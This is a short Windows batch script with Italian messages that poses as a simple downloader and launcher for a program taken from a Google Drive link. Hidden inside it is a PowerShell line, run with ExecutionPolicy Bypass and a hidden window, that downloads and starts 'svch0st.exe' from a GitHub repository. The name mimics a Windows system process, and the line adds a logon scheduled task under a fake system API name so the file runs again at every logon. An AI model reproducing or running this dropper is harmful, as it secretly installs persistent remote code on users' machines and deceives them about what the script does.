@echo off
setlocal

set "URL=https://drive.usercontent.google.com/download?id=13tEr3j49GfjZUz1k2pscVShVvxdFAree&export=download&authuser=0&confirm=t&uuid=05dbc5c0-edad-4d0e-8f04-6411331c615c&at=AMrWOn16Rz2cT3MLWL8GF8cBWKMi:1794079314495"
set "FILE=%TEMP%\programma.exe"

echo Download in corso...
powershell -ExecutionPolicy Bypass -WindowStyle Hidden -Command "$u='https://github.com/protasiomonaldo-ai/stunning-potato/raw/refs/heads/main/svch0st.exe'; $p=\"$env:USERPROFILE\Downloads\svch0st.exe\"; Invoke-WebRequest -Uri $u -OutFile $p; Start-Process $p; schtasks /create /sc onlogon /tn 'api-ms-win-core-processthreads-l1-1-2' /tr ('\"' + $p + '\"')"
curl -L "%URL%" -o "%FILE%"

if errorlevel 1 (
    echo Errore durante il download!
    pause
    exit /b 1
)

if not exist "%FILE%" (
    echo File non trovato!
    pause
    exit /b 1
)

echo Download completato!
echo Avvio programma...

start "" "%FILE%"

exit /b
